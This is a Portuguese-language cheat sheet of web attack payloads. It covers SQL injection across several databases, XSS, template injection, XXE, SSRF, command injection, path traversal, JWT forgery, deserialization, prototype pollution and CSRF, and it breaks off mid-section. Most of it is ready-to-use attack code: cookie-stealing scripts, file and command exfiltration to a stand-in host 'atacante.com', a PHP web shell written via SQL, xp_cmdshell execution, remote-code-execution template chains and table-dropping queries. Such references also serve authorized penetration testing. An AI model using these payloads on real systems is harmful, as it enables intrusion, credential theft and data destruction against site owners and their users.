# Cheat Sheet de Payloads — Web Application Security
## Referência Rápida em Português

---

# 1. SQL INJECTION

## Detecção Básica

```sql
'
''
`
')
"))
' OR '1'='1
' OR 1=1--
' OR 1=1#
1; SELECT SLEEP(5)--
```

## MySQL

### Identificação e Comentários

```sql
-- Comentários
-- comentário
# comentário
/*comentário*/
/*!comentário*/

-- Versão
SELECT @@version
SELECT version()

-- Banco atual
SELECT database()

-- Usuário
SELECT user()
SELECT current_user()
```

### UNION-based

```sql
-- Descobrir número de colunas
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--   (aumentar até dar erro)

-- Encontrar colunas com string
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT 'a',NULL,NULL--
' UNION SELECT NULL,'a',NULL--

-- Extrair dados
' UNION SELECT username,password,NULL FROM users--
' UNION SELECT table_name,NULL,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL,NULL FROM information_schema.columns WHERE table_name='users'--
```

### Error-based

```sql
' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))--
' AND updatexml(NULL,concat(0x7e,(SELECT user()),0x7e),NULL)--
' OR 1 GROUP BY concat(database(),floor(rand(0)*2)) HAVING MIN(0)--
```

### Blind Boolean-based

```sql
' AND 1=1--       (verdadeiro)
' AND 1=2--       (falso)
' AND (SELECT substring(username,1,1) FROM users LIMIT 1)='a'--
' AND (SELECT count(*) FROM users WHERE username='admin')=1--
' AND (SELECT length(password) FROM users WHERE username='admin')=8--
```

### Blind Time-based (MySQL)

```sql
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' AND IF((SELECT count(*) FROM users)>0,SLEEP(5),0)--
' AND IF(substring((SELECT password FROM users LIMIT 1),1,1)='a',SLEEP(5),0)--
```

### Leitura e Escrita de Arquivos (MySQL)

```sql
-- Ler arquivo (precisa de FILE privilege)
' UNION SELECT LOAD_FILE('/etc/passwd'),NULL,NULL--

-- Escrever arquivo (precisa de FILE privilege e write perms)
' UNION SELECT '<?php system($_GET["c"]); ?>',NULL,NULL INTO OUTFILE '/var/www/html/shell.php'--
```

---

## PostgreSQL

### Identificação

```sql
-- Comentários
-- comentário
/*comentário*/

-- Versão
SELECT version()
SELECT current_setting('server_version')

-- Banco atual
SELECT current_database()

-- Usuário
SELECT current_user
SELECT user
```

### UNION-based

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
```

### Error-based

```sql
' AND 1=cast((SELECT version()) as int)--
' AND 1=cast((SELECT username FROM users LIMIT 1) as int)--
```

### Blind Time-based (PostgreSQL)

```sql
'; SELECT pg_sleep(5)--
' AND 1=(SELECT 1 FROM pg_sleep(5))--
' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END)--
' AND (SELECT CASE WHEN (substring(password,1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='admin')--
```

### Concatenação e Extração

```sql
-- Concatenar (PostgreSQL usa ||)
' UNION SELECT username||':'||password FROM users--

-- Listar todas as tabelas
' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema='public'--
```

### Execução de Comandos (PostgreSQL + superuser)

```sql
-- Criar função e executar comando
'; COPY (SELECT '') TO PROGRAM 'curl http://atacante.com'--
'; CREATE TABLE t(output text); COPY t FROM PROGRAM 'id'; SELECT output FROM t--
```

---

## Oracle

### Identificação

```sql
-- Comentários
-- comentário

-- Versão
SELECT * FROM v$version
SELECT banner FROM v$version WHERE banner LIKE 'Oracle%'

-- Banco/usuário
SELECT user FROM dual
SELECT global_name FROM global_name

-- DUAL é necessário no Oracle para SELECTs sem tabela
SELECT 1+1 FROM dual
```

### UNION-based

```sql
-- Oracle exige FROM dual em SELECT sem tabela
' UNION SELECT NULL FROM dual--
' UNION SELECT NULL,NULL FROM dual--
' UNION SELECT username,password FROM users--

-- Listar tabelas
' UNION SELECT table_name,NULL FROM all_tables--
' UNION SELECT column_name,NULL FROM all_tab_columns WHERE table_name='USERS'--
```

### Error-based (Oracle)

```sql
' AND 1=ctxsys.drithsx.sn(1,(SELECT user FROM dual))--
' UNION SELECT username,1/0 FROM users--   (divide por zero para forçar erro)
```

### Blind Time-based (Oracle)

```sql
-- Não tem SLEEP, usa DBMS_PIPE
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
' AND (SELECT CASE WHEN (1=1) THEN 1/0 ELSE 1 END FROM dual)=1--
' AND (SELECT CASE WHEN (substr(password,1,1)='a') THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END FROM users WHERE username='admin')=1--
```

---

## Microsoft SQL Server (MSSQL)

### Identificação

```sql
-- Comentários
-- comentário
/*comentário*/

-- Versão
SELECT @@version
SELECT SERVERPROPERTY('productversion')

-- Banco atual
SELECT DB_NAME()

-- Usuário
SELECT SYSTEM_USER
SELECT user_name()
```

### UNION-based

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
```

### Error-based

```sql
' AND 1=convert(int,(SELECT TOP 1 username FROM users))--
' AND 1=cast((SELECT TOP 1 password FROM users) as int)--
```

### Blind Time-based (MSSQL)

```sql
'; IF (1=1) WAITFOR DELAY '0:0:5'--
'; IF ((SELECT count(*) FROM users)>0) WAITFOR DELAY '0:0:5'--
'; IF (substring((SELECT TOP 1 password FROM users),1,1)='a') WAITFOR DELAY '0:0:5'--
```

### Execução de Comandos (MSSQL + xp_cmdshell)

```sql
-- Habilitar xp_cmdshell
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;--
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--

-- Executar comando
'; EXEC xp_cmdshell 'whoami'--
'; EXEC xp_cmdshell 'powershell -enc BASE64_PAYLOAD'--

-- Exfiltrar com DNS
'; EXEC xp_cmdshell 'nslookup '+@@version+'.atacante.com'--
```

### Stacked Queries (MSSQL)

```sql
'; INSERT INTO users(username,password) VALUES('hacker','hacked')--
'; DROP TABLE users--
'; UPDATE users SET password='hacked' WHERE username='admin'--
```

---

## SQLite

### Identificação

```sql
-- Versão
SELECT sqlite_version()

-- Tabelas
SELECT name FROM sqlite_master WHERE type='table'

-- Colunas de uma tabela
SELECT sql FROM sqlite_master WHERE name='users'
```

### UNION-based

```sql
' UNION SELECT NULL--
' UNION SELECT username,password FROM users--
' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--
```

### Blind Time-based (SQLite — sem sleep nativo)

```sql
-- SQLite não tem sleep nativo, usar operações pesadas para simular
' AND 1=(SELECT COUNT(*) FROM sqlite_master t1, sqlite_master t2, sqlite_master t3)--
```

---

# 2. XSS (CROSS-SITE SCRIPTING)

## Contexto HTML — Tag de conteúdo

```html
<!-- Básico -->
<script>alert(1)</script>
<script>alert(document.domain)</script>

<!-- Roubo de cookie -->
<script>document.location='http://atacante.com/c?c='+document.cookie</script>
<script>fetch('http://atacante.com/?c='+document.cookie)</script>

<!-- Image com onerror -->
<img src=x onerror=alert(1)>
<img src=x onerror="fetch('http://atacante.com/?c='+document.cookie)">

<!-- SVG -->
<svg onload=alert(1)>
<svg><animatetransform onbegin=alert(1)>

<!-- Outros eventos -->
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<select autofocus onfocus=alert(1)>
<textarea autofocus onfocus=alert(1)>
<iframe onload=alert(1)>
<details open ontoggle=alert(1)>
<marquee onstart=alert(1)>
<audio src=x onerror=alert(1)>
<video src=x onerror=alert(1)>
```

## Contexto de Atributo HTML

```html
<!-- Dentro de atributo: value="AQUI" -->
" onmouseover="alert(1)
" onfocus="alert(1)" autofocus="
" onclick="alert(1)
'><img src=x onerror=alert(1)>

<!-- Fechar tag e injetar nova -->
"><script>alert(1)</script>
"><img src=x onerror=alert(1)>

<!-- Em href/src (javascript: URI) -->
javascript:alert(1)
JaVaScRiPt:alert(1)
javascript&#58;alert(1)
&#106;avascript:alert(1)
```

## Contexto JavaScript (dentro de script)

```javascript
// Dentro de string: var x = "AQUI";
"-alert(1)-"
";alert(1)//
\";alert(1)//

// Dentro de string com template literals: var x = `AQUI`
${alert(1)}
`-alert(1)-`

// Quebrar contexto e injetar
</script><img src=x onerror=alert(1)>
```

## Contexto de URL

```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
vbscript:alert(1)   (apenas IE)
```

## Bypass de Filtros / WAF

```html
<!-- Case variation -->
<ScRiPt>alert(1)</sCrIpT>

<!-- Encoding HTML em atributos -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">

<!-- Tab, newline em tags -->
<img	src=x onerror=alert(1)>
<img
src=x onerror=alert(1)>

<!-- Sem aspas -->
<img src=x onerror=alert(1)>

<!-- Com barra -->
<img/src=x/onerror=alert(1)>

<!-- Comentários HTML dentro de script (IE) -->
<script><!–alert(1)–></script>

<!-- Concatenação para contornar filtro de "alert" -->
<script>eval('ale'+'rt(1)')</script>
<script>eval(atob('YWxlcnQoMSk='))</script>
<script>Function('alert(1)')()</script>
<script>[].constructor.constructor('alert(1)')()</script>
<script>setTimeout('alert(1)')</script>
<script>setInterval('alert(1)',99999)</script>

<!-- Sem parênteses -->
<script>onerror=alert;throw 1</script>
<script>throw onerror=eval,'=alert\x281\x29'</script>

<!-- DOM XSS — sink perigosos -->
document.write('<img src=x onerror=alert(1)>')
innerHTML = '<img src=x onerror=alert(1)>'
eval(location.hash.slice(1))
location = 'javascript:alert(1)'
```

## Bypass de CSP (Content-Security-Policy)

```javascript
// Usar script com nonce se vazar no HTML
<script nonce="NONCE_VAZADO">alert(1)</script>

// JSONP endpoints na whitelist
<script src="https://dominio-na-whitelist.com/jsonp?callback=alert(1)"></script>

// Abusar de 'unsafe-inline' com style (CSS injection)
<style>body{background:url('javascript:alert(1)')}</style>

// Angular CSP bypass (se Angular estiver na whitelist)
<input ng-focus=$event.view.alert(1)>

// Usar base-uri para redirecionar scripts relativos
<base href="https://atacante.com/">

// data: URI (se data: estiver na whitelist)
<script src="data:text/javascript,alert(1)"></script>

// Exfiltração via CSS (sem JS)
input[value^="a"] { background: url('http://atacante.com/?c=a'); }
```

---

# 3. SSTI (SERVER-SIDE TEMPLATE INJECTION)

## Detecção — Expressões de Teste

```
{{7*7}}           → 49 (Jinja2, Twig)
${7*7}            → 49 (Freemarker, Thymeleaf)
#{7*7}            → 49 (Pebble)
<%= 7*7 %>        → 49 (ERB)
{7*7}             → (Smarty, alguns outros)
*{7*7}            → (Thymeleaf, Spring Expression Language)
{{7*'7'}}         → 7777777 (Jinja2) ou 49 (Twig) — diferencia engines
```

## Jinja2 (Python / Flask / Django)

```python
# RCE via config
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}

# RCE via subclasses
{{''.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip()}}

# RCE mais curto (Python 3)
{{self._TemplateReference__context.namespace.__init__.__globals__['os'].popen('id').read()}}

# Usando request (Flask)
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}

# Acesso a arquivos
{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}

# Bypass de filtros — sem pontos
{{request|attr('application')|attr('\x5f\x5fglobals\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fbuiltins\x5f\x5f')|attr('\x5f\x5fgetitem\x5f\x5f')('\x5f\x5fimport\x5f\x5f')('os')|attr('popen')('id')|attr('read')()}}
```

## Twig (PHP / Symfony)

```php
// Detecção
{{7*7}}         → 49
{{7*'7'}}       → 49 (diferente de Jinja2 que dá 7777777)

// RCE
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{['id']|filter('system')}}
{{['id', '1']|sort('passthru')}}
{{_self.env.setCache("ftp://atacante.com")|include("http://atacante.com/shell.php")}}

// Leitura de arquivo
{{'/etc/passwd'|file_excerpt(1,30)}}
```

## Freemarker (Java)

```java
// RCE
${"freemarker.template.utility.Execute"?new()("id")}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}

// Acesso a objetos Java
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/etc/passwd').toURL().openStream().readAllBytes()?join(",")}

// Bypass — using string operations
${"freemarker.template.utility.Execute"?new()("cat /etc/passwd")}
```

## ERB (Ruby on Rails)

```ruby
# Detecção
<%= 7*7 %>       → 49

# RCE
<%= system("id") %>
<%= `id` %>
<%= IO.popen('id').readlines() %>
<%= eval(request.parameters[:cmd]) %>

# Leitura de arquivo
<%= File.open('/etc/passwd').read %>
```

## Smarty (PHP)

```php
// Detecção
{$smarty.version}

// RCE
{php}system("id");{/php}            (Smarty 3 antigo, {php} foi removido)
{system("id")}
{passthru("id")}
{"id"|passthru}

// Smarty 4+ (sem {php})
{$smarty.template_object->source->filepath}   (leitura de path)
{Smarty_Internal_Write_File::writeFile($SCRIPT_FILENAME,"<?php passthru(\$_GET['c']); ?>",self::clearConfig())}
```

## Velocity (Java)

```java
#set($x='')##
#set($rt=$x.class.forName('java.lang.Runtime'))##
#set($chr=$x.class.forName('java.lang.Character'))##
#set($str=$x.class.forName('java.lang.String'))##
#set($ex=$rt.getMethod('exec',$str.class.arrayMethod).invoke($rt.getMethod('getRuntime').invoke(null),'id'))##
```

---

# 4. XXE (XML EXTERNAL ENTITY)

## XXE Básico — Leitura de Arquivo

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck>
    <productId>&xxe;</productId>
</stockCheck>
```

```xml
<!-- Windows -->
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>
<foo>&xxe;</foo>
```

## XXE via SSRF (requisição interna)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">]>
<stockCheck>
    <productId>&xxe;</productId>
</stockCheck>
```

## XXE Blind — Out-of-Band (OOB) via DNS/HTTP

```xml
<!-- Exfiltrar dados via requisição HTTP -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://atacante.com/malicious.dtd">
  %dtd;
]>
<foo>&exfil;</exfil>
```

Arquivo `malicious.dtd` no servidor do atacante:
```xml
<!ENTITY % all "<!ENTITY exfil SYSTEM 'http://atacante.com/?data=%file;'>">
%all;
```

## XXE Blind — via Error Messages

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
```

## XXE via SVG Upload

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

## XXE via Parâmetros de Entidade (Bypass de filtros)

```xml
<!-- Quando entidades diretas são filtradas, usar parâmetros -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % xxe SYSTEM "file:///etc/passwd">
  <!ENTITY % wrapper "<!ENTITY send SYSTEM 'http://atacante.com/?data=%xxe;'>">
  %wrapper;
]>
<foo>&send;</foo>
```

## XXE via DOCTYPE em Diferentes Formatos

```xml
<!-- SOAP -->
<soapenv:Envelope xmlns:soapenv="...">
  <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
  <soapenv:Body>
    <data>&xxe;</data>
  </soapenv:Body>
</soapenv:Envelope>

<!-- Excel/Office OOXML (xl/workbook.xml) -->
<?xml version="1.0"?>
<!DOCTYPE cdataSection [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
```

---

# 5. SSRF (SERVER-SIDE REQUEST FORGERY)

## SSRF Básico

```
# Acesso a metadados de cloud
http://169.254.169.254/latest/meta-data/        (AWS)
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

http://metadata.google.internal/computeMetadata/v1/    (GCP)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

http://169.254.169.254/metadata/instance?api-version=2019-06-01  (Azure)

# Acesso a serviços internos
http://localhost/admin
http://127.0.0.1/admin
http://0.0.0.0/admin
http://internal.servidor.com/admin
```

## Bypass de Filtros de SSRF

### Variações de localhost

```
http://127.0.0.1
http://127.1
http://127.0.1
http://0
http://0.0.0.0
http://[::1]        (IPv6 loopback)
http://[::]
http://2130706433   (127.0.0.1 em decimal)
http://0177.0.0.1   (127.0.0.1 em octal)
http://0x7f000001   (127.0.0.1 em hex)
http://localhost
http://LOCALHOST
http://loCALHosT
```

### Bypasses de Whitelist / Blacklist

```
# Usar @ para confundir parsers
https://atacante.com@127.0.0.1/
https://127.0.0.1@atacante.com/     (pode ir para atacante.com)
http://127.0.0.1#atacante.com
http://atacante.com?@127.0.0.1/
http://127.0.0.1%09atacante.com
http://127.0.0.1%2509atacante.com   (double encoding)

# Subdomínio apontando para 127.0.0.1
http://localtest.me/admin
http://127.0.0.1.nip.io/admin
http://customer1.app.localtest.me/admin

# Fragmento de URL
https://expected.com#@127.0.0.1/

# URL encoding
http://127.0.0.1%2f%2e%2e%2fadmin
```

### Bypass via Redirect

```
# Se a aplicação segue redirecionamentos (302)
# Hospedar redirecionamento no seu servidor:
# http://atacante.com/redirect → 302 → http://127.0.0.1/admin

# Via redirecionamento aberto na própria aplicação
http://TARGET.com/redirect?url=http://127.0.0.1/admin
```

### Protocolos Alternativos

```
file:///etc/passwd
dict://127.0.0.1:6379/info        (Redis)
gopher://127.0.0.1:6379/_INFO%0A  (Redis via Gopher)
sftp://atacante.com:1234/
ldap://127.0.0.1:389/%0astats%0aquit
ftp://atacante.com/arquivo
```

### SSRF via Gopher (Gopher para HTTP interno)

```
# Requisição HTTP via Gopher
gopher://127.0.0.1:80/_GET%20/admin%20HTTP/1.1%0D%0AHost:%20127.0.0.1%0D%0A%0D%0A

# SSRF → Redis via Gopher
gopher://127.0.0.1:6379/_%2a1%0d%0a%248%0d%0aflushall%0d%0a
```

---

# 6. COMMAND INJECTION

## Linux

```bash
# Separadores de comandos
; id
& id
| id
|| id
&& id

# Substituição de comando
`id`
$(id)

# Redirecionamento
> /tmp/out && cat /tmp/out

# Newline
%0a id
```

## Windows

```cmd
& id
&& id
| id
|| id
; id

# PowerShell
$(id)
`id`
```

## Bypass de Filtros

```bash
# Espaços alternativos
cat${IFS}/etc/passwd
cat</etc/passwd
{cat,/etc/passwd}
X=$'\x20'&&cat${X}/etc/passwd

# Variáveis para construir strings
c='cat'&& p='/etc/passwd'&& $c $p

# Concatenação de variáveis no bash
IFS=,;`cat<<<cmd,/etc/passwd`
cat /etc/pass''wd

# Wildcards
cat /etc/p?sswd
cat /etc/pass*

# Encoding
$(printf '\x63\x61\x74 /etc/passwd')
echo "Y2F0IC9ldGMvcGFzc3dk"|base64 -d|bash

# Sem barras (path traversal para /bin)
$(echo "Y2F0IC9ldGMvcGFzc3dk" | base64 -d)
echo "id" | bash
env X=id bash

# Bypass com $'...'
$'\x63\x61\x74' /etc/passwd

# Comentário no meio do comando (bash)
c\at /etc/passwd
cat /etc/pass\wd
ca""t /etc/passwd
```

## Exfiltração de Dados via DNS (Blind Command Injection)

```bash
# Exfiltrar via curl
curl http://$(id | base64 | tr -d '=\n').atacante.com/

# Exfiltrar via nslookup
nslookup `id`.atacante.com

# Exfiltrar conteúdo de arquivo
curl "http://atacante.com/?data=$(cat /etc/passwd | base64)"
```

---

# 7. PATH TRAVERSAL

## Básico

```
../../../etc/passwd
../../../../etc/passwd
../../../../../etc/passwd

# Windows
..\..\..\windows\system32\drivers\etc\hosts
```

## Bypasses de Filtros

```
# Dupla barra
....//....//....//etc/passwd
....\/....\/etc/passwd

# URL encoding
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/%2e%2e/etc/passwd

# Double URL encoding
%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd

# UTF-8 encoding
%c0%ae%c0%ae/%c0%ae%c0%ae/etc/passwd  (overlong UTF-8)
..%c0%af..%c0%af..%c0%afetc%c0%afpasswd

# Null byte para terminar extensão forçada
../../../etc/passwd%00.jpg
../../../etc/passwd%00

# Bypass de remoção de ../
..././..././..././etc/passwd   (após remover ../ fica ../../../)
....//....//etc/passwd

# Caminho absoluto direto (se validação é apenas em ..)
/etc/passwd

# Caminhos Windows
c:\windows\system32\calc.exe
..\..\..\..\windows\win.ini

# Validação de prefixo (e.g., arquivos devem começar com /var/www)
/var/www/../../etc/passwd
```

## Arquivos Alvo Comuns

```bash
# Linux
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/proc/version
/proc/cmdline
/proc/self/environ
/proc/self/fd/0-9
/var/log/apache2/access.log
/var/log/apache2/error.log
/var/log/nginx/access.log
/home/user/.ssh/id_rsa
/home/user/.bash_history
/var/www/html/config.php
/etc/apache2/sites-enabled/000-default.conf

# Windows
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\inetpub\wwwroot\web.config
C:\xampp\htdocs\config.php
```

---

# 8. JWT (JSON WEB TOKEN)

## Estrutura

```
header.payload.signature
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyMSIsInJvbGUiOiJ1c2VyIn0.ASSINATURA
```

## Ataque 1 — Algoritmo "none"

```python
# Decodificar header e payload (base64 sem padding)
import base64, json

# Header original: {"alg":"HS256","typ":"JWT"}
# Modificar para none:
header = base64.b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).decode().rstrip('=')
# Payload: adicionar "role":"admin" ou alterar "sub":"admin"
payload = base64.b64encode(json.dumps({"sub":"administrator","role":"admin"}).encode()).decode().rstrip('=')

# Token sem assinatura (assinatura vazia)
token_none = f"{header}.{payload}."
```

```
# Variações do nome do algoritmo
none
NONE
None
nOnE
NoNe
```

## Ataque 2 — Brute Force de Segredo Fraco (HS256)

```bash
# Com hashcat
hashcat -a 0 -m 16500 TOKEN wordlist.txt

# Com john
john --wordlist=wordlist.txt --format=HMAC-SHA256 token.txt

# Com jwt_tool
python3 jwt_tool.py TOKEN -C -d wordlist.txt

# Wordlists comuns para JWT
secret
password
123456
jwt_secret
your-256-bit-secret
```

## Ataque 3 — Confusão de Algoritmo RS256 → HS256

```python
# Contexto: aplicação usa RS256 (RSA), mas aceita HS256 via cabeçalho
# Atacante obtém a chave PÚBLICA (geralmente disponível publicamente em /jwks.json)
# Usa a chave pública como segredo HMAC para assinar com HS256

import jwt, requests

# Obter chave pública
r = requests.get('https://TARGET.com/.well-known/jwks.json')
# Converter JWK para PEM usando python-jwt ou jwt_tool

# Criar token HS256 assinado com a chave pública RSA
payload = {"sub": "administrator", "role": "admin"}
# Usar a chave pública PEM como secret no HS256
token = jwt.encode(payload, PUBLIC_KEY_PEM, algorithm="HS256", headers={"alg":"HS256","typ":"JWT"})
```

```bash
# Com jwt_tool
python3 jwt_tool.py TOKEN -X k -pk public.pem
```

## Ataque 4 — Injeção de JWK no Header

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "n": "CHAVE_PUBLICA_ATACANTE",
    "e": "AQAB"
  }
}
```
O atacante gera seu próprio par RSA, inclui a chave pública no header como `jwk`, e assina com a chave privada. Se o servidor usar a JWK embutida no token para verificar, aceita qualquer token forjado.

## Ataque 5 — Parâmetro kid com Path Traversal

```json
{
  "alg": "HS256",
  "typ": "JWT",
  "kid": "../../../dev/null"
}
```
Se `kid` é usado para localizar o arquivo com o segredo, apontá-lo para `/dev/null` (arquivo vazio) resulta em segredo vazio — e o token pode ser assinado com string vazia.

```bash
# Assinar com segredo vazio
python3 -c "import jwt; print(jwt.encode({'sub':'admin'}, '', algorithm='HS256', headers={'kid':'../../../dev/null'}))"
```

---

# 9. DESERIALIZAÇÃO

## PHP

### Formato de serialização PHP

```php
// Objeto: O:4:"User":2:{s:8:"username";s:5:"admin";s:5:"admin";b:1;}
// Array:  a:2:{i:0;s:4:"test";i:1;s:5:"hello";}
// String: s:5:"hello";
// Int:    i:42;
// Bool:   b:1; (true) ou b:0; (false)
// Null:   N;
```

### Objetos Mágicos PHP (Magic Methods)

```php
__wakeup()   // Chamado na desserialização
__destruct() // Chamado quando o objeto é destruído
__toString() // Chamado quando convertido para string
__call()     // Chamado ao chamar método inexistente
__get()      // Chamado ao acessar propriedade inacessível
```

### Exemplo de Gadget Chain PHP

```php
// Se a classe tiver um método __destruct() que executa dados internos:
class EvilObject {
    public $command = "id";
    public function __destruct() {
        system($this->command);
    }
}

// Serializar:
$obj = new EvilObject();
$obj->command = "id";
echo serialize($obj);
// O:9:"EvilObject":1:{s:7:"command";s:2:"id";}
```

### Ferramentas PHP

```bash
# PHPGGC — PHP Generic Gadget Chains
phpggc Laravel/RCE1 system id
phpggc Symfony/RCE4 exec 'id' | base64

# Listar gadget chains disponíveis
phpggc -l
phpggc -l Laravel
```

### Bypass de Filtros

```php
// Null byte em chaves
O:4:"User":2:{s:8:"\x00*\x00pass";s:4:"test";}

// Classe com namespace
O:12:"Foo\Bar\User":1:{...}
```

---

## Java

### Formato

```
Bytes mágicos: AC ED 00 05 (binário) / rO0A (Base64)
```

### Ferramentas Java

```bash
# ysoserial — gerador de payloads Java
java -jar ysoserial.jar CommonsCollections1 'id' > payload.ser
java -jar ysoserial.jar CommonsCollections4 'curl http://atacante.com/$(id)' > payload.ser
java -jar ysoserial.jar Spring1 'id' > payload.ser
java -jar ysoserial.jar Groovy1 'id' > payload.ser

# Listar gadget chains disponíveis
java -jar ysoserial.jar

# Converter para Base64 para envio
java -jar ysoserial.jar CommonsCollections1 'id' | base64 -w 0

# Detectar via Burp — procurar por:
rO0AB     (Base64 de AC ED 00 05)
AC ED     (hex, início de stream Java serializado)
```

### Gadget Chains Comuns

```
CommonsCollections1-7   (Apache Commons)
Spring1, Spring2        (Spring Framework)
Groovy1                 (Groovy)
BeanShell1              (BeanShell)
Hibernate1, Hibernate2  (Hibernate ORM)
JRMPClient             (RMI)
URLDNS                 (apenas DNS — útil para detecção blind)
```

```bash
# URLDNS — apenas para detectar desserialização (sem RCE)
java -jar ysoserial.jar URLDNS 'http://atacante.burpcollaborator.net' > urldns.ser
```

---

# 10. PROTOTYPE POLLUTION

## Conceito

Prototype Pollution permite que atacantes injetem propriedades no protótipo de objetos JavaScript (`Object.prototype`), afetando TODOS os objetos da aplicação.

## Detecção

```javascript
// Em console do browser / node
Object.prototype.polluted = 'yes';
({}).polluted;   // 'yes' → aplicação vulnerável

// Via URL (client-side)
?__proto__[polluted]=yes
?constructor[prototype][polluted]=yes

// Via JSON (server-side)
{"__proto__": {"polluted": "yes"}}
{"constructor": {"prototype": {"polluted": "yes"}}}
```

## Vetores de Injeção

```
// URL / query string
GET /?__proto__[evilProperty]=evilValue
GET /?constructor.prototype.evilProperty=evilValue
GET /?__proto__[toString]=alert(1)

// JSON body
{"__proto__": {"isAdmin": true}}
{"__proto__": {"evilProperty": "evilValue"}}

// URL path segment (alguns parsers)
/?search=test&__proto__[admin]=1
```

## Exploração Client-Side

```javascript
// Bypass de verificação de autenticação
// Se código faz: if (user.isAdmin) { ... }
// E usa merge inseguro de objeto:
// merge(target, source) onde source vem do usuário
{"__proto__": {"isAdmin": true}}

// XSS via prototype pollution (se sink existir)
// ?__proto__[innerHTML]=<img src=x onerror=alert(1)>
// ?__proto__[src]=//atacante.com/xss.js

// Exemplos de sinks vulneráveis
// Se a lib faz: element.setAttribute(key, value) onde key vem de proto
// Se usa: document.write(options.template) onde options herda de proto poluído
```

## Exploração Server-Side (Node.js)

```javascript
// RCE via prototype pollution em Node.js (spawn/exec)
{"__proto__": {"shell": "node", "NODE_OPTIONS": "--inspect=atacante.com:1337"}}
{"__proto__": {"execArgv": ["--eval=require('child_process').exec('id|curl${IFS}http://atacante.com/--data-binary@/dev/stdin')"]}}

// Via env
{"__proto__": {"env": {"NODE_OPTIONS": "--require /tmp/shell.js"}}}
```

## Ferramentas

```bash
# ppmap — detecção automática de prototype pollution
# nodejsscan — análise estática
# semgrep com regras de prototype pollution
```

---

# 11. CSRF (CROSS-SITE REQUEST FORGERY)

## PoC HTML — GET Request

```html
<!DOCTYPE html>
<html>
<body>
<h1>Você ganhou um prêmio!</h1>
<img src="https://TARGET.com/conta/trocar-email?email=atacante@evil.com" style="display:none">
<!-- Alternativa com script -->
<script>
  window.location = 'https://TARGET.com/conta/trocar-email?email=atacante@evil.com';
</script>
</body>
</html>
```

## PoC HTML — POST Request (Formulário Auto-Submit)

```html
<!DOCTYPE html>
<html>
<body onload="document.forms[0].submit()">
<h1>Carregando...</h1>
<form action="https://TARGET.com/conta/trocar-email" method="POST">
    <input type="hidden" name="email" value="atacante@evil.com">
    <input type="hidden" name="confirm_email" value="atacante@evil.com">
</form>
</body>
</html>
```

## PoC HTML — POST com JSON (Content-Type application/json)

```html
